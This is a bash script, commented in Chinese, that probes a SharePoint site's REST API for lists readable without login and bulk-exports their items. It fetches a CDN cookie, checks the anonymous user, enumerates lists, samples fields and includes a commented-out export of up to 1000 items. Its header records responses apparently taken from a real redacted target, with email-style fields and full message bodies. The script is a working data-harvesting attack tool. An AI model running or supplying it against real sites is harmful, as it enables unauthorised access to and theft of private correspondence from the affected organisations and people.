#!/usr/bin/env bash
# SharePoint REST API 匿名可读列表检测与批量导出
# 用法: ./sharepoint_api_lists_anon_read.sh https://<TARGET> [列表Title]
# 观测到的真实响应（示例目标，脱敏后）:
#   GET /_api/web/currentuser -> 200 {"d":{"CurrentUser":null}}
#   GET /_api/web/lists?$select=Title,ItemCount&$top=200 -> 200 70687B, d.results 200 条
#   GET /_api/web/lists(guid'<GUID>')/items?$top=220&$select=Id,Assunto,De,Para,Cc -> 200 105013B, count=220
#   GET /_api/web/lists(guid'<GUID>')/items?$top=3 -> 200 13916B, 正文全文
set -u
HOST="${1:?usage: $0 https://<TARGET> [LIST_TITLE]}"
LIST_TITLE="${2:-}"
OUT=./sp_out
mkdir -p "$OUT"
HDR=(-H 'Accept: application/json;odata=verbose')

# 0) Azion/CDN 前置时先拿 security cookie，避免 302 循环
curl -sS --noproxy '*' -k -c "$OUT/jar.txt" -o /dev/null "$HOST/" || true
COOKIE=(-b "$OUT/jar.txt" -b 'security=true')

echo "[1] 匿名身份 currentuser"
curl -sS --noproxy '*' -k "${HDR[@]}" "${COOKIE[@]}" \
  "$HOST/_api/web/currentuser" -o "$OUT/currentuser.json" \
  -w '  http=%{http_code} size=%{size_download}\n'

echo "[2] 列表枚举 lists"
curl -sS --noproxy '*' -k "${HDR[@]}" "${COOKIE[@]}" \
  "$HOST/_api/web/lists?\$select=Title,ItemCount&\$top=200" -o "$OUT/lists.json" \
  -w '  http=%{http_code} size=%{size_download}\n'
python3 - "$OUT" <<'PY'
import json,sys
p=sys.argv[1]+'/lists.json'
try:
    d=json.load(open(p))
    rs=d.get('d',{}).get('results',[])
except Exception as e:
    print('  parse fail:',e); sys.exit(0)
print(f'  列表数={len(rs)}')
for x in rs:
    print(f"   - {x.get('Title')}\titems={x.get('ItemCount')}\tid={x.get('Id')}")
PY

# 3) 指定列表：先取 3 条全字段看列名，再按 $select 批量
if [ -n "$LIST_TITLE" ]; then
  echo "[3] 列表 $LIST_TITLE 匿名可读性"
  curl -sS --noproxy '*' -k "${HDR[@]}" "${COOKIE[@]}" \
    "$HOST/_api/web/lists/GetByTitle('$LIST_TITLE')/items?\$top=3" -o "$OUT/sample.json" \
    -w '  http=%{http_code} size=%{size_download}\n'
  python3 - "$OUT" <<'PY'
import json,sys
try:
    d=json.load(open(sys.argv[1]+'/sample.json'))
    rs=d.get('d',{}).get('results',[])
    print('  样本条数=',len(rs))
    if rs:
        print('  字段=',sorted(k for k in rs[0].keys() if not k.startswith('__')))
        print('  __next=', 'd.__next' in d)
except Exception as e:
    print('  parse fail:',e)
PY
fi

# 4) 参考：GUID 形式的整体导出（列名按实际语言替换）
# curl -sS --noproxy '*' -k -H 'Accept: application/json;odata=verbose' -b 'security=true' \
#   "$HOST/_api/web/lists(guid'<GUID>')/items?\$top=1000&\$select=Id,Title" -o "$OUT/items.json"